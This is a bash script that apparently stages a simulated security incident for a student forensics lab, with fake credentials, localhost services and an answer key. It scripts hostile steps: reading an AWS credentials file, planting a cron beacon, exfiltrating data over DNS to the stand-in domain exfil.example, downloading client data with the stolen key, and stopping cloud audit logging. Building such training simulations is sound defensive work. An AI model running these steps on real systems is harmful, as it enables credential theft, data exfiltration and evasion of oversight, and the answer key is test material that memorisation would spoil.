#!/usr/bin/env bash
# simulate_incident.sh (LAB ONLY): SIM-2026-012. Starts the Stage 5 lab services with the collection plan, sets up lab-only
# fake credentials and data, then plays an attacker from 127.0.0.77. Writes the ANSWER KEY to answer-key/truth.txt; the
# investigation must not read it. Refuses outside the plan's window or host.
set -u; cd "$(dirname "$0")/.."; L=/home/student/labs/cybersecurity_engineering/p5v2; K=answer-key/truth.txt; M=P8-V2-SIM
grep -q '^status: approved' sim/sim-plan.yaml && [ "$(hostname)" = lab-vm ] || { echo REFUSED; exit 1; }
now=$(date +%s); [ $now -ge $(date -d 2026-11-04T15:00:00-05:00 +%s) ] && [ $now -le $(date -d 2026-11-04T18:00:00-05:00 +%s) ] || { echo "REFUSED: outside window"; exit 1; }
truth() { echo "$(date -u +%FT%T.%3NZ) $*" >> $K; }
: > $K; bash $L/stop.sh >/dev/null 2>&1; rm -f $L/col/{sshd.log,dns.log,cloud_recording.jsonl}
bash $L/start.sh plan >/dev/null 2>&1; sleep 2
# collection for this incident (the lab's collection plan, extended): admin command execution, credential file reads, cron watches
auditctl -a always,exit -F arch=b64 -S execve -F uid=30042 -k admin_exec
install -d -o vetadmin -m 700 ~vetadmin/.aws
printf '[default]\naws_access_key_id = AKIDLABEXAMPLE0001\naws_secret_access_key = lab-only-fake\n# %s fake lab key\n' $M > ~vetadmin/.aws/credentials
chown vetadmin ~vetadmin/.aws/credentials; chmod 600 ~vetadmin/.aws/credentials
auditctl -w /home/vetadmin/.aws/credentials -p r -k cred_read
for p in /etc/crontab /etc/cron.d /var/spool/cron; do auditctl -w $p -p wa -k cron_file; done
python3 - <<P
import boto3
kw=dict(endpoint_url="http://127.0.0.1:4566",region_name="eu-west-2",aws_access_key_id="AKIDLABSETUP0002",aws_secret_access_key="lab")
s3=boto3.client("s3",**kw); ct=boto3.client("cloudtrail",**kw)
for b in ("examplevet-backups","examplevet-trail"): s3.create_bucket(Bucket=b,CreateBucketConfiguration={"LocationConstraint":"eu-west-2"})
s3.put_object(Bucket="examplevet-backups",Key="exports/clients-2026-10.csv",Body=b"id,name,pet\n1,Fictional Owner,Cat\n")
ct.create_trail(Name="examplevet-audit",S3BucketName="examplevet-trail"); ct.start_logging(Name="examplevet-audit")
P
truth "SETUP done (setup key AKIDLABSETUP0002; not part of the incident)"; sleep 3
SSH="ssh -q -i $L/keys/admin -p 2222 -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -b 127.0.0.77 vetadmin@127.0.0.1"
truth "S1 identity: SSH login vetadmin from 127.0.0.77 with the admin key (T1078)"
$SSH 'id; hostname; ls -a ~; sleep 2; cat ~/.aws/credentials > /dev/null; sleep 2; (crontab -l 2>/dev/null; echo "*/30 * * * * /bin/true # P8-V2-SIM beacon") | crontab -' &
sleep 1; truth "S2 endpoint: discovery (id, hostname, ls) (T1033, T1083)"; sleep 2
truth "S3 endpoint: read ~/.aws/credentials (T1552.001)"; sleep 2
truth "S4 endpoint: persistence via crontab (T1053.003)"; wait; sleep 3
truth "S5 network: DNS exfiltration, 3 hex-labelled queries to exfil.example (T1048.003)"
$SSH 'for c in 636c69656e7473 2d323032362d 31302e637376; do dig +short +tries=1 +time=1 @127.0.0.2 $c.exfil.example >/dev/null; done'
sleep 3
truth "S6 cloud: stolen key lists buckets and objects, downloads clients-2026-10.csv (T1530)"
python3 - <<P
import boto3
kw=dict(endpoint_url="http://127.0.0.1:4566",region_name="eu-west-2",aws_access_key_id="AKIDLABEXAMPLE0001",aws_secret_access_key="lab")
s3=boto3.client("s3",**kw); s3.list_buckets(); s3.list_objects_v2(Bucket="examplevet-backups"); s3.get_object(Bucket="examplevet-backups",Key="exports/clients-2026-10.csv")["Body"].read()
P
sleep 3
truth "S7 cloud: stolen key stops the audit trail (T1685.002)"
python3 -c "
import boto3; boto3.client('cloudtrail',endpoint_url='http://127.0.0.1:4566',region_name='eu-west-2',aws_access_key_id='AKIDLABEXAMPLE0001',aws_secret_access_key='lab').stop_logging(Name='examplevet-audit')"
sleep 2; truth "END"
# collect raw evidence as an analyst would receive it (no answer key)
cp $L/col/sshd.log $L/col/dns.log $L/col/cloud_recording.jsonl collected/
ausearch -i -k admin_exec -k cred_read 2>/dev/null > /dev/null; for k in admin_exec cred_read cron_file; do ausearch -i -k $k --start today > collected/audit-$k.txt 2>/dev/null; done
ausearch -i -m USER_AUTH,USER_LOGIN,CRYPTO_KEY_USER,CRYPTO_SESSION,USER_START,USER_END --start today > collected/audit-sshd.txt 2>/dev/null
echo "collected: $(ls collected | tr '\n' ' ')"; cat $K
